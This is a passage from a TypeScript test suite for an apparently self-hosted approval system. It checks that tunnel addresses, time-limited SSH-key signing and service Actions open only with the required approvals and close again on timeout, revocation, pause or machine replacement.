      expect(await call(f, { port: 5174 })).toMatchObject(asks);
    });

    const ends: Readonly<Record<string, (f: Fixture, id: string) => unknown>> = {
      End: (f, request) => f.op("bot", "card.look_end", { cardId: "dev", request }),
      "its time": async (f) => (f.advance(HOUR + 10), f.settle()),
      "the share": (f) => (f.unshare(), f.changed()),
      "an approver": (f) => (f.grant("shed", "jo", { id: "jo" }), f.changed()),
      Pause: (f) => (f.pause(true), f.changed()),
    };
    for (const [what, end] of Object.entries(ends))
      scenario(`the address goes with ${what}, and a machine that comes back opens nothing`, async (f) => {
        ready(f);
        const id = await open(f);
        const repairs = f.repairs();
        await end(f, id);
        expect(addresses(f)).toEqual([]);
        // The machine serves nothing there, also while the card names the address. Cloudflare plans again.
        expect(repairs).toHaveBeenCalled();
        expect(await served(f)).toEqual([]);
        f.pause(false);
        f.share(TWO);
        f.grant("garden", "jo", { id: "jo" });
        f.changed();
        reports(f, id);
        expect(addresses(f)).toEqual([]);
        expect(await served(f)).toEqual([]);
        // Also when kitshn does not know the approvals any more.
        f.advance(5 * HOUR);
        reports(f, id);
        expect(addresses(f)).toEqual([]);
        expect(await call(f)).toMatchObject(asks);
      });

    const dev = (more: object = {}, workload: object = {}) => {
      const capabilities = { workload: { driver: "local-port", hostname: at.hostname, ...workload } };
      return card("dev", { roomId: "garden", placeId: "box", capabilities: capabilities as never, ...more });
    };
    /** What each card serves through the tunnel of the machine. */
    const hosts = async (f: Fixture) => {
      f.sites.sent.length = 0;
      await f.push();
      type Sent = { type: string; tables: { cardId: string; tunnelHosts?: string[] }[] };
      const sent = (f.sites.sent as Sent[]).findLast(({ type }) => type === "grants");
      return Object.fromEntries((sent?.tables ?? []).map((each) => [each.cardId, each.tunnelHosts ?? []]));
    };
    const combined = (f: Fixture, on: boolean) => {
      putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: on ? "on" : "off" }));
      f.flags.enabled = on;
    };
    const changes: Readonly<Record<string, readonly [(f: Fixture) => unknown, ((f: Fixture) => unknown)?]>> =
      {
        "another machine": [
          (f) => {
            putCard(f.sql, card("box2", { roomId: "garden", capabilities: { place: {} } }));
            putCard(f.sql, dev({ placeId: "box2" }));
          },
        ],
        "another address on the card": [(f) => putCard(f.sql, dev({}, { hostname: "new.example.com" }))],
        "a deleted card": [(f) => f.sql.exec("DELETE FROM cards WHERE id='dev'")],
        "a lockdown": [
          (f) => putMeta(f.sql, PAUSE_MODE_KEY, "lockdown"),
          (f) => putMeta(f.sql, PAUSE_MODE_KEY, "off"),
        ],
        "combined approvals switched off": [(f) => combined(f, false), (f) => combined(f, true)],
      };
    for (const [what, [end, back]] of Object.entries(changes))
      scenario(`the address goes with ${what}, and does not come back`, async (f) => {
        ready(f);
        const id = await open(f);
        await end(f);
        f.changed();
        await f.settle();
        expect(addresses(f)).toEqual([]);
        expect((await hosts(f))["dev"] ?? []).toEqual([]);
        await back?.(f);
        putCard(f.sql, dev());
        f.changed();
        reports(f, id);
        expect(addresses(f)).toEqual([]);
        expect(openLooks(f.sql, Date.now())).toEqual([]);
      });

    scenario("names each address of the card that opens", async (f) => {
      ready(f);
      const other = { hostname: "other.example.com" };
      expect(await page(f, (await call(f)).askId)).not.toContain("it opens with this one");
      const asked = await call(f, other);
      expect(await page(f, asked.askId)).toContain(
        `The card has the address ${at.hostname} too, and it opens with this one.`,
      );
      await both(f, asked.askId);
      expect(await call(f, other)).toMatchObject({ ok: true });
      const service = { kind: "port", port: at.port };
      f.reports("localhost", [{ kind: "tunnel", cardId: "dev", ...other, service, approved: asked.askId }]);
      expect((await hosts(f))["dev"]!.toSorted()).toEqual([at.hostname, other.hostname]);
    });

    scenario("a card that turns public after the approvals asks again", async (f) => {
      ready(f);
      const asked = await call(f);
      await both(f, asked.askId);
      putWire(f.sql, {
        id: "pub",
        targetKind: "card",
        targetId: "dev",
        who: "everyone",
        level: "view",
        ops: null,
        endsAt: null,
        asks: null,
        needsPasskey: false,
      } as never);
      f.changed();
      const again = await call(f);
      expect(again).toMatchObject(asks);
      expect(again.askId).not.toBe(asked.askId);
      expect(await page(f, again.askId)).toContain("Anyone on the internet can open this app.");
    });

    scenario("a lost answer of the machine leaves the end as it is", async (f) => {
      ready(f);
      const asked = await call(f);
      await both(f, asked.askId);
      f.sites.fails = true;
      expect(await call(f)).toMatchObject({ ok: false });
      const { until } = openLooks(f.sql, Date.now())[0]!;
      f.sites.fails = false;
      f.advance(600_000);
      expect((await call(f)).data.endsAt).toBe(until);
    });

    scenario("two ports, one after the other: each End ends its own", async (f) => {
      ready(f);
      const one = await open(f);
      const asked = await call(f, { port: 5174 });
      await both(f, asked.askId);
      expect(await call(f, { port: 5174 })).toMatchObject({ ok: true });
      reports(f, asked.askId);
      const { looks } = readState(f.sql, loadGraph(f.sql), "owner" as never, Date.now());
      expect(new Set(looks!.map(({ from }) => from))).toEqual(new Set(["5173", "5174"]));
      const end = (request: string) => f.op("bot", "card.look_end", { cardId: "dev", request });
      await end(one);
      expect(addresses(f)).toEqual([at.hostname]);
      await end(asked.askId!);
      expect(addresses(f)).toEqual([]);
    });

    scenario("only a local port that nobody opened loses its address", async (f) => {
      ready(f);
      const put = (id: string, workload: object) =>
        putCard(f.sql, card(id, { roomId: "garden", placeId: "box", capabilities: { workload } as never }));
      put("compose", { driver: "compose", hostnames: ["c1.example.com", "c2.example.com"] });
      put("service", { driver: "service", hostnames: ["s.example.com"] });
      put("site", { driver: "site", hostnames: ["p.example.com"] });
      put("port", { driver: "port", hostname: "g.example.com", port: 25565, protocol: "tcp" });
      put("opened", { driver: "local-port", hostname: "l1.example.com" });
      put("closed", { driver: "local-port", hostname: "l2.example.com" });
      put("elsewhere", { driver: "local-port", hostname: "l3.example.com" });
      f.changed();
      const tunnel = (id: string, hostname: string) => {
        return { kind: "tunnel", cardId: id, hostname, service: { kind: "port", port: 4000 } };
      };
      f.reports("localhost", [tunnel("opened", "l1.example.com")]);
      f.reports("mods", [tunnel("elsewhere", "l4.example.com")]);
      const served = {
        compose: ["c1.example.com", "c2.example.com"],
        service: ["s.example.com"],
        site: ["p.example.com"],
        port: ["g.example.com"],
        opened: ["l1.example.com"],
        closed: [],
        elsewhere: ["l3.example.com", "l4.example.com"],
      };
      expect(await hosts(f)).toMatchObject(served);
      f.restart();
      expect(await hosts(f)).toMatchObject(served);
      // A row of a later version, on no machine. It must not stop the policy of the others.
      const future = { workload: { driver: "future", hostname: "odd.example.com" } } as never;
      putCard(f.sql, card("future", { roomId: "garden", capabilities: future }));
      expect(await hosts(f)).toMatchObject(served);
    });

    scenario("the machine hears ahead when the address goes", async (f) => {
      ready(f);
      f.share(TWO, { endsAt: Date.now() + 60_000 });
      await open(f);
      const [{ until }] = openLooks(f.sql, Date.now()) as unknown as [{ until: number }];
      f.sites.sent.length = 0;
      await f.push();
      type Tables = { cardId: string; tunnelHosts?: string[] }[];
      const sent = (
        f.sites.sent as {
          type: string;
          tables: Tables;
          policy: { transitions: { at: number; value: { tables: Tables } }[] };
        }[]
      ).findLast(({ type }) => type === "grants")!;
      const hosts = (tables: Tables) => tables.find(({ cardId: id }) => id === "dev")!.tunnelHosts;
      expect(hosts(sent.tables)).toEqual([at.hostname]);
      expect(hosts(sent.policy.transitions.find((each) => each.at === until)!.value.tables)).toEqual([]);
    });

    scenario("asks nobody for a card on the local network, whose door no approval closes", async (f) => {
      ready(f);
      putCard(f.sql, dev({}, { ingress: "lan", lanPort: 8080 }));
      f.changed();
      expect((await call(f)).error!.message).toContain("answers only on the local network");
      expect(f.requests()).toEqual([]);
    });

    scenario("asks nobody where it cannot work", async (f) => {
      ready(f, "4.22.0");
      expect((await call(f)).error!.message).toContain("Update that machine first");
      ready(f);
      expect((await call(f, { hostname: "dev.example.org" })).error!.message).toContain(
        "cannot be the address",
      );
      reports(f);
      expect((await call(f)).error!.message).toContain("has a port at dev.example.com already");
      expect(f.requests()).toEqual([]);
    });

    scenario(
      "tells a caller who wants to ask nobody that this step needs approvals of its own",
      async (f) => {
        ready(f);
        const workload = { driver: "local-port", hostname: "x.example.org" };
        const input = { name: "x", roomId: "garden", placeId: "box", capabilities: { workload } };
        const create = async () =>
          (
            await f.post("bot", "/op/card.create", JSON.stringify(input), { "x-kitshn-no-ask": "1" })
          ).json<Answer>();
        expect(await create()).toMatchObject({ error: { code: "approval", message: EACH_ASKS } });
        expect(f.requests()).toEqual([]);
        // One person who approves alone is asked the same way.
        f.unshare();
        f.grant("garden", "bot", { id: "asks", asks: "owner" });
        expect(await create()).toMatchObject({ error: { code: "approval", message: EACH_ASKS } });
      },
    );

    scenario("an ordinary share opens it as before, for as long as nobody stops it", async (f) => {
      ready(f, "4.22.0");
      f.grant("garden", "bot", { id: "plain" });
      expect(await call(f, { approved: { request: "x", until: 1 } })).toMatchObject({ ok: true });
      expect(JSON.parse(JSON.stringify(f.sites.inputs.at(-1)))).toEqual(at);
      reports(f);
      f.advance(5 * HOUR);
      expect(addresses(f)).toEqual([at.hostname]);
      expect(openLooks(f.sql, Date.now())).toEqual([]);
    });
  });

  scenario("a card with a driver of a later version stops nothing for the others", async (f) => {
    f.unshare();
    machine(f);
    putCard(f.sql, card("next", { roomId: "garden", capabilities: { place: {} } }));
    const at = (id: string, workload: object) =>
      putCard(f.sql, card(id, { roomId: "garden", placeId: "box", capabilities: { workload } as never }));
    at("app", { driver: "compose", hostnames: ["app.example.com"] });
    at("odd", { driver: "future", hostname: "odd.example.com" });
    const works = async (name: string) => {
      f.changed();
      expect(await f.op("owner", "card.set_data", { cardId: "app", name })).toMatchObject({ ok: true });
      const state = readState(f.sql, loadGraph(f.sql), "owner" as never, Date.now());
      expect(state.cards.map(({ id }) => id)).toEqual(expect.arrayContaining(["app", "odd"]));
      f.sites.sent.length = 0;
      await f.push();
      type Sent = { type: string; tables: { cardId: string; tunnelHosts?: string[] }[] };
      const policy = (f.sites.sent as Sent[]).findLast(({ type }) => type === "grants")!;
      expect(policy.tables.find((each) => each.cardId === "app")!.tunnelHosts).toEqual(["app.example.com"]);
    };
    await works("One");
    f.restart();
    await works("Two");
    // Something can run there, so it does not count as an empty card.
    const moved = await f.op("owner", "card.set_place", { cardId: "odd", placeId: "next" });
    expect(moved.error!.message).toContain("does not know what runs here");
    const workload = { driver: "compose", hostnames: ["odd.example.com"] };
    const set = { cardId: "odd", capability: "workload", config: workload };
    expect((await f.op("owner", "card.set_capability", set)).error!.message).toContain("remove its workload");
    expect(await f.op("owner", "card.delete", { cardId: "odd" })).toMatchObject({ ok: true });
  });

  describe("an SSH key, for a quarter of an hour", () => {
    const MINUTES = 15 * 60_000;
    const dana = { keyBlob: "a2V5", comment: "dana@macbook", fingerprint: "SHA256:" + "A".repeat(43) };
    const other = { keyBlob: "b3RoZXI=", comment: "work", fingerprint: "SHA256:" + "B".repeat(43) };
    const ready = (f: Fixture, keys = [dana]) => {
      machineOf(f);
      putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
      f.sites.keys = keys;
      f.sites.plugins = [
        {
          plugin: "ssh-agent",
          version: "1.0.0",
          external: false,
          capability: { targets: ["place"] },
          ops: [
            { name: "ssh-agent.identities", mode: "call", level: "view" },
            { name: "ssh-agent.sign", mode: "call", level: "control" },
          ],
        },
      ];
      f.restart();
    };
    const ask = (f: Fixture, more: object = {}, who = "bot") =>
      f.op(who, "exec.ssh_key", { cardId: "box", purpose: "ssh-auth", ...more });
    const sign = (f: Fixture, more: object = {}, who = "bot") =>
      f.op(who, "ssh-agent.sign", {
        cardId: "box",
        fingerprint: dana.fingerprint,
        keyBlob: dana.keyBlob,
        data: "ZGF0YQ==",
        flags: 0,
        purpose: "ssh-auth",
        summary: "SSH login as deploy",
        ...more,
      });
    const signed = (f: Fixture) => f.sites.calls.filter((op) => op === "ssh-agent.sign").length;
    const open = async (f: Fixture, more: object = {}) => {
      const asked = await ask(f, more);
      expect(asked, JSON.stringify(asked)).toMatchObject(asks);
      await both(f, asked.askId);
      const opened = await ask(f, more);
      expect(opened, JSON.stringify(opened)).toMatchObject({ ok: true, data: { ...dana } });
      return { id: asked.askId!, until: opened.data.endsAt as number };
    };

    const PAGES = {
      "ssh-auth": [
        "Log in elsewhere with an SSH key",
        "every server that knows this key",
        "pushing code",
        "ssh -A",
        "Only for logins",
      ],
      sshsig: ["Sign with an SSH key", "any commit, tag or file", "It opens no login"],
    } as const;
    for (const [purpose, says] of Object.entries(PAGES))
      scenario(`${purpose}: the page names the key and what it gives away`, async (f) => {
        ready(f);
        const asked = await ask(f, { purpose });
        const { headline, lines, undo, access } = (await f.view("jo", asked.askId!))!.decision!;
        const text = [headline, ...lines.map((each) => each.text)].join(" ");
        for (const part of [...says, 'The key: "dana@macbook", as its owner named it', dana.fingerprint])
          expect(text).toContain(part);
        expect(access).toEqual({ ms: MINUTES });
        expect(JSON.stringify(undo)).toContain(purpose === "sshsig" ? "good for ever" : "a key of their own");
      });

    scenario("signs as often as needed with this key for this, until the same end", async (f) => {
      ready(f);
      expect((await sign(f)).error!.message).toContain("Nobody approved this key for this now");
      const { id, until } = await open(f);
      expect(until).toBeGreaterThan(Date.now() + MINUTES - 60_000);
      expect(until).toBeLessThanOrEqual(Date.now() + MINUTES);
      for (let times = 0; times < 3; times++) expect(await sign(f)).toMatchObject({ ok: true });
      f.advance(MINUTES / 2);
      expect(await ask(f)).toMatchObject({ ok: true, data: { endsAt: until } });
      expect(openLooks(f.sql, Date.now())).toMatchObject([{ id, terminal: "exec.ssh_key", until }]);
      expect(f.requests()).toEqual(["consumed"]);
      // Another key, the other kind, something that is neither, and another caller.
      for (const wrong of [{ fingerprint: other.fingerprint }, { purpose: "sshsig" }, { purpose: "raw" }])
        expect((await sign(f, wrong)).ok, JSON.stringify(wrong)).toBe(false);
      expect((await sign(f, {}, "kim")).ok).toBe(false);
      expect(signed(f)).toBe(3);
      expect(await ask(f, { purpose: "sshsig" })).toMatchObject(asks);
      // It opens nothing to read, and no terminal.
      const list = () => f.op("bot", "ssh-agent.identities", { cardId: "box" });
      const read = () => f.sites.calls.filter((name) => name === "ssh-agent.identities").length;
      const before = read();
      const listed = await list();
      expect(listed).toMatchObject(asks);
      expect(read()).toBe(before);
      await both(f, listed.askId);
      expect(await list()).toMatchObject({ ok: true });
      expect(read()).toBe(before + 1);
      expect(await f.op("bot", "jobs.list", { cardId: "box" })).toMatchObject(asks);
    });

    const ends: Readonly<Record<string, (f: Fixture, id: string) => unknown>> = {
      "its time": async (f) => (f.advance(MINUTES + 10), f.settle()),
      End: (f, request) => f.op("bot", "card.look_end", { cardId: "box", request }),
      "End of an owner": (f, request) => f.op("owner", "card.look_end", { cardId: "box", request }),
      "the share": (f) => (f.unshare(), f.changed()),
      "an approver": (f) => (f.grant("shed", "jo", { id: "jo" }), f.changed()),
      Pause: (f) => (f.pause(true), f.changed()),
      "a Pause that is over": async (f) => {
        expect(await f.op("owner", "pause.set", { paused: true })).toMatchObject({ ok: true });
        expect(await f.op("owner", "pause.set", { paused: false })).toMatchObject({ ok: true });
      },
      "combined approvals switched off": async (f) => {
        putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
        f.flags.enabled = false;
        f.changed();
        await f.settle();
      },
    };
    for (const [what, end] of Object.entries(ends))
      scenario(`signs nothing after ${what}`, async (f) => {
        ready(f);
        const { id } = await open(f);
        await end(f, id);
        expect((await sign(f)).ok).toBe(false);
        f.pause(false);
        putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "on" }));
        f.flags.enabled = true;
        f.share(TWO);
        f.grant("garden", "jo", { id: "jo" });
        f.changed();
        expect((await sign(f)).ok).toBe(false);
        expect(signed(f)).toBe(0);
        expect(await ask(f)).toMatchObject(asks);
      });

    /** What `ssh-keygen -Y sign -n <namespace>` hands to an agent. */
    const message = (namespace: string) => {
      const parts = [namespace, "", "sha512", new Uint8Array(64)].map(sshString);
      return { purpose: "sshsig", data: base64Of(concatBytes(utf8("SSHSIG"), ...parts)) };
    };
    scenario("signs for git and for files, and not what a service takes as a login", async (f) => {
      ready(f);
      await open(f, { purpose: "sshsig" });
      for (const namespace of ["git", "file"])
        expect(await sign(f, message(namespace)), namespace).toMatchObject({ ok: true });
      for (const wrong of [message("login@corp"), { purpose: "sshsig" }, { purpose: "sshsig", data: "?" }])
        expect((await sign(f, wrong)).error!.message).toContain("signatures of git and of files");
      expect(signed(f)).toBe(2);
      // An ordinary share signs each of them, as before.
      f.grant("garden", "bot", { id: "plain", ops: ["ssh-agent.sign"] });
      f.changed();
      expect(await sign(f, message("login@corp"))).toMatchObject({ ok: true });
    });

    for (const more of [
      { siteButton: { cardId: "box", grantedBy: "owner" } },
      { plugin: { name: "x", placeId: "box" } },
      { cause: { deliveryId: "d1", depth: 1 } },
      { preview: true },
    ])
      scenario(`${Object.keys(more)[0]}: signs nothing on what its member opened`, async (f) => {
        ready(f);
        await open(f);
        const sent = {
          cardId: "box",
          ...dana,
          data: "ZGF0YQ==",
          flags: 0,
          purpose: "ssh-auth",
          summary: "x",
        };
        expect((await f.as({ memberId: "bot", ...more }, "ssh-agent.sign", sent)).ok).toBe(false);
        expect(signed(f)).toBe(0);
        expect(await sign(f)).toMatchObject({ ok: true });
      });

    scenario("the name of a key stays inside its quotation marks", async (f) => {
      ready(f, [{ ...dana, comment: 'test", which opens only the test server. "' }]);
      const { lines } = (await f.view("jo", (await ask(f)).askId!))!.decision!;
      const named = lines.find(({ text }) => text.startsWith("The key:"))!;
      expect(named.text.split('"')).toHaveLength(3);
    });

    scenario("a share that only wants a passkey never reads that it needs approvals", async (f) => {
      ready(f, [dana, other]);
      f.unshare();
      f.grant("garden", "kim", { needsPasskey: true });
      f.changed();
      const input = { cardId: "box", purpose: "ssh-auth" };
      const { error } = await f.own("kim", "exec.ssh_key", input, { noAsk: true });
      expect(error).toMatchObject({ code: "approval" });
      expect(error!.message).not.toBe(EACH_ASKS);
    });

    scenario("another machine or another key needs its own approvals", async (f) => {
      ready(f);
      await open(f);
      putCard(f.sql, card("box2", { roomId: "garden", capabilities: { place: {} } }));
      f.changed();
      expect((await sign(f, { cardId: "box2" })).ok).toBe(false);
      f.sites.keys = [other];
      expect(await ask(f)).toMatchObject(asks);
      expect((await sign(f, { fingerprint: other.fingerprint, keyBlob: other.keyBlob })).ok).toBe(false);
      expect(signed(f)).toBe(0);
    });

    scenario("a computer that replaces the one of the caller signs nothing", async (f) => {
      ready(f);
      f.share(TWO, { who: "studio" });
      const place = (clientId: string) => {
        const key = { kind: "public", publicKey: "x", fingerprint: "y" };
        const capabilities = { place: { machine: { clientId, key } } as JsonObject };
        putCard(f.sql, card("box", { roomId: "garden", capabilities }));
        f.changed();
      };
      const as = (externalId: string, op: string, input: object) =>
        f.as({ verifier: "token", externalId }, op, { cardId: "box", purpose: "ssh-auth", ...input });
      const sent = { ...dana, data: "ZGF0YQ==", flags: 0, summary: "x" };
      place("studio.access");
      const asked = await as("studio.access", "exec.ssh_key", {});
      await both(f, asked.askId);
      expect(await as("studio.access", "exec.ssh_key", {})).toMatchObject({ ok: true });
      expect(await as("studio.access", "ssh-agent.sign", sent)).toMatchObject({ ok: true });
      place("new.access");
      expect((await as("new.access", "ssh-agent.sign", sent)).ok).toBe(false);
    });

    scenario("End stops the next signature, and not one that is on its way", async (f) => {
      ready(f);
      const { id } = await open(f);
      let answer = () => {};
      f.sites.wait = new Promise((done) => (answer = done));
      const late = sign(f);
      await f.done();
      expect(signed(f)).toBe(1);
      await f.op("bot", "card.look_end", { cardId: "box", request: id });
      answer();
      expect(await late).toMatchObject({ ok: true });
      expect((await sign(f)).ok).toBe(false);
    });

    scenario("ends with a share that ends sooner, and starts when the key is used", async (f) => {
      ready(f);
      const endsAt = Date.now() + 300_000;
      f.share(TWO, { endsAt });
      expect((await open(f)).until).toBe(endsAt);
      f.advance(400_000);
      f.share(TWO);
      f.changed();
      const asked = await ask(f);
      await both(f, asked.askId);
      f.advance(20 * HOUR);
      const until = (await ask(f)).data.endsAt as number;
      expect(until - Date.now()).toBeGreaterThan(MINUTES - 60_000);
      expect(until - Date.now()).toBeLessThanOrEqual(MINUTES);
    });

    scenario("asks nobody without one clear key, and names no other", async (f) => {
      ready(f, []);
      expect((await ask(f)).error!.message).toBe("This machine offers no SSH key.");
      f.sites.keys = [dana, other];
      const { message, code } = (await ask(f)).error!;
      // `kitshn ssh-agent` stops on this code, and says why.
      expect(code).toBe("invalid");
      expect(message).toContain("several SSH keys. Name the right one with --key");
      for (const secret of [dana.comment, dana.fingerprint, other.comment, other.fingerprint])
        expect(message).not.toContain(secret);
      expect((await ask(f, { fingerprint: "SHA256:" + "C".repeat(43) })).error!.message).toContain(
        "no SSH key with this fingerprint",
      );
      expect(f.requests()).toEqual([]);
      expect(await ask(f, { fingerprint: dana.fingerprint })).toMatchObject(asks);
    });

    describe("with one approver", () => {
      const one = (f: Fixture) => {
        ready(f);
        f.unshare();
        f.grant("garden", "bot", { id: "one", asks: "owner" });
        f.changed();
      };
      scenario("asks once for the key, and then signs with it for a quarter of an hour", async (f) => {
        one(f);
        // `kitshn ssh-agent` reads from this answer that it has to ask first.
        const early = await f.as({ memberId: "bot", noAsk: true }, "exec.ssh_key", {
          cardId: "box",
          purpose: "ssh-auth",
        });
        expect(early.error, JSON.stringify(early)).toMatchObject({ code: "approval", message: EACH_ASKS });
        const alone = await sign(f);
        expect(alone.askId).toBeUndefined();
        expect(alone.error!.message).toContain("Nobody approved this key for this now");
        const asked = await ask(f);
        expect(asked).toMatchObject(asks);
        expect((await sign(f)).ok).toBe(false);
        expect(await f.approve("owner", asked.askId)).toEqual({ accepted: true });
        expect(await ask(f)).toMatchObject({ ok: true, data: { ...dana } });
        for (let times = 0; times < 3; times++) expect(await sign(f)).toMatchObject({ ok: true });
        expect((await sign(f, { fingerprint: other.fingerprint })).ok).toBe(false);
        expect((await sign(f, { purpose: "sshsig" })).ok).toBe(false);
        f.advance(MINUTES + 10);
        expect((await sign(f)).ok).toBe(false);
        expect(signed(f)).toBe(3);
        expect(f.sql.exec("SELECT 1 FROM asks").toArray()).toEqual([]);
      });
      for (const [what, end] of Object.entries(ends))
        scenario(`signs nothing after ${what}`, async (f) => {
          one(f);
          const { askId } = await ask(f);
          await f.approve("owner", askId);
          expect(await ask(f)).toMatchObject({ ok: true });
          expect(await sign(f)).toMatchObject({ ok: true });
          // The two that name somebody else, or another share, than here.
          if (what === "an approver") {
            f.sql.exec("DELETE FROM wires WHERE who='owner'");
            f.grant("kitshn", "jo", { id: "new-owner" });
            f.changed();
          } else if (what === "the share") {
            f.sql.exec("DELETE FROM wires WHERE id='one'");
            f.changed();
          } else await end(f, askId!);
          expect((await sign(f)).ok).toBe(false);
          expect(signed(f)).toBe(1);
        });
      scenario("signs nothing after its person signed out the login", async (f) => {
        ready(f);
        f.unshare();
        f.grant("garden", "kim", { id: "one", asks: "owner" });
        f.changed();
        const key = { cardId: "box", purpose: "ssh-auth" };
        const data = { ...key, ...dana, data: "ZGF0YQ==", flags: 0, summary: "x" };
        const { askId } = await f.own("kim", "exec.ssh_key", key);
        await f.approve("owner", askId);
        expect(await f.own("kim", "exec.ssh_key", key)).toMatchObject({ ok: true });
        expect(await f.own("kim", "ssh-agent.sign", data)).toMatchObject({ ok: true });
        f.newLogin("kim");
        f.advance(2000);
        await f.identity("kim", "disown", { requestId: askId });
        expect((await f.own("kim", "ssh-agent.sign", data)).ok).toBe(false);
        expect((await f.op("kim", "ssh-agent.sign", data)).ok).toBe(false);
        expect(signed(f)).toBe(1);
      });
      scenario("signs nothing for a computer that took the place of the one that asked", async (f) => {
        ready(f);
        f.unshare();
        f.grant("garden", "studio", { id: "one", asks: "owner" });
        const place = (clientId: string) => {
          const key = { kind: "public", publicKey: "x", fingerprint: "y" };
          const capabilities = { place: { machine: { clientId, key } } as JsonObject };
          putCard(f.sql, card("box", { roomId: "garden", capabilities }));
          f.changed();
        };
        const as = (externalId: string, op: string, more: object = {}) =>
          f.as({ verifier: "token", externalId }, op, { cardId: "box", purpose: "ssh-auth", ...more });
        const data = { ...dana, data: "ZGF0YQ==", flags: 0, summary: "x" };
        place("studio.access");
        const { askId } = await as("studio.access", "exec.ssh_key");
        await f.approve("owner", askId);
        expect(await as("studio.access", "exec.ssh_key")).toMatchObject({ ok: true });
        expect(await as("studio.access", "ssh-agent.sign", data)).toMatchObject({ ok: true });
        place("new.access");
        expect((await as("new.access", "ssh-agent.sign", data)).ok).toBe(false);
        expect((await as("studio.access", "ssh-agent.sign", data)).ok).toBe(false);
      });
      scenario(
        "a signature that somebody asked for before is answered there, and nothing asks beside it",
        async (f) => {
          one(f);
          f.flags.enabled = false;
          f.changed();
          const first = await sign(f);
          expect(first.askId).toBeTruthy();
          f.flags.enabled = true;
          f.changed();
          expect((await sign(f)).askId).toBe(first.askId);
          const yes = {
            askId: first.askId,
            answer: "approve",
            duration: "once",
            targetScope: "card",
            opScope: "op",
          };
          expect(await f.op("owner", "ask.answer", yes)).toMatchObject({ ok: true });
          expect(await sign(f)).toMatchObject({ ok: true });
          // That one was good for one signature.
          expect((await sign(f)).error!.message).toContain("Nobody approved this key for this now");
          expect(f.requests()).toEqual([]);
        },
      );
    });

    scenario("tells somebody without a share nothing, and does not ask the machine", async (f) => {
      ready(f, []);
      const { calls } = f.sites;
      calls.length = 0;
      const refused = await ask(f, {}, "kim");
      expect(refused.ok).toBe(false);
      expect(refused.error!.message).not.toContain("SSH key");
      expect(calls).toEqual([]);
    });

    scenario("a share for signatures alone is enough, and an ordinary one signs as before", async (f) => {
      ready(f);
      f.share(TWO, { ops: ["ssh-agent.sign"] });
      f.changed();
      expect(await ask(f)).toMatchObject(asks);
      f.unshare();
      f.grant("garden", "bot", { id: "plain", ops: ["ssh-agent.sign"] });
      f.changed();
      expect(await sign(f)).toMatchObject({ ok: true });
      const { data } = await ask(f);
      expect(data).toEqual(dana);
      expect(openLooks(f.sql, Date.now())).toEqual([]);
      // It needs no single key, so the command line goes on.
      f.sites.keys = [dana, other];
      expect((await ask(f)).error).toMatchObject({ code: "not-found" });
    });
  });
});

describe("a service, which runs without a container", () => {
  const files = { count: 42, digest: "a".repeat(64) };
  const PUBLISH = {
    cardId: "status",
    command: ["node", "server.js"],
    port: 8080,
    files,
    envNames: ["TOKEN", "REGION"],
  };
  const SECRET = "hunter2-very-secret";
  const APPLY = {
    cardId: "status",
    command: ["./archive.sh", "--watch"],
    cwd: "/srv/photos",
    env: { TOKEN: SECRET },
    secretKeys: ["TOKEN"],
  };
  const ready = (f: Fixture) => {
    vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dana");
    machineOf(f);
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
    const on = (id: string, roomId: string, workload: object) =>
      putCard(f.sql, card(id, { roomId, placeId: "box", capabilities: { workload } as never }));
    on("status", "garden", { driver: "service", hostnames: ["status.example.com"] });
    on("photos", "garden", { driver: "compose" });
    on("diary", "shed", { driver: "compose" });
    f.sites.plugins = [
      {
        plugin: "service",
        version: "3.0.0",
        external: false,
        capability: { workload: ["service"] },
        ops: [
          { name: "service.publish", mode: "session", level: "control" },
          { name: "service.apply", mode: "call", level: "control" },
        ],
      },
    ];
    f.restart();
    f.changed();
  };
  const publish = (f: Fixture, more: object = {}, who = "bot") =>
    f.op(who, "service.publish", { ...PUBLISH, key: "k".repeat(43), ...more });
  const apply = (f: Fixture, more: object = {}, who = "bot") =>
    f.op(who, "service.apply", { ...APPLY, ...more });
  const page = async (f: Fixture, askId: string) => {
    const { command, decision } = (await f.view("jo", askId))!;
    for (const { text } of decision!.lines) expect(text).not.toMatch(/does not know|\(none\)/);
    const facts = Object.fromEntries(command!.facts.map(({ label, value }) => [label, value]));
    const lines = decision!.lines.flatMap(({ kind, text }) => (kind === "decides" ? [text] : []));
    const of = (wanted: string) =>
      decision!.lines.flatMap(({ kind, text }) => (kind === wanted ? [text] : []));
    return { command: command!, facts, lines, final: of("final"), details: of("detail") };
  };
  const ended = (f: Fixture, jobId: string, code: number) => {
    f.report(jobId, { kind: "start" });
    f.report(jobId, { kind: "exit", code, signal: null });
  };

  describe("with Actions, which the card gets when it is live", () => {
    const backup = {
      title: "Backup",
      level: "control",
      run: ["restic", "backup"],
      schedule: "0 3 * * *",
    };
    const set = (f: Fixture, actions: object, who = "bot") =>
      f.op(who, "actions.configure", { cardId: "status", actions });
    const started = async (f: Fixture, actions: object = { backup }) => {
      const { askId } = await apply(f, { actions });
      await both(f, askId);
      expect(await apply(f, { actions })).toMatchObject({ ok: true });
      // The machine never hears of them.
      expect(f.sites.inputs.at(-1)).toMatchObject({ command: APPLY.command });
      expect(JSON.stringify(f.sites.inputs)).not.toContain("restic");
      return askId!;
    };
    const approvalOf = async (f: Fixture) => {
      const { data } = await f.op("owner", "actions.schedules", { cardId: "status" });
      return data.schedules[0]?.approval;
    };
    const night = async (f: Fixture) => {
      f.advance(24 * HOUR);
      await f.ticks();
    };

    const onCard = (f: Fixture) =>
      loadGraph(f.sql).cards.get("status" as never)!.capabilities["actions"]?.config;

    scenario("one request covers both, and they go on when the service stops", async (f) => {
      ready(f);
      const start = vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue({ pid: 1 });
      const { askId } = await publish(f, { actions: { backup } });
      const { lines, final } = await page(f, askId!);
      expect(lines.join()).toContain("Action backup · Runs by itself, every day at 03:00 UTC, as bot.");
      expect(final).toHaveLength(1);
      const request = await started(f);
      expect(await set(f, { backup })).toMatchObject({ ok: true });
      expect(await approvalOf(f)).toMatchObject({ request, by: ["jo", "owner"], ended: null });
      f.sites.plugins = f.sites.plugins!.map((each: any) => ({
        ...each,
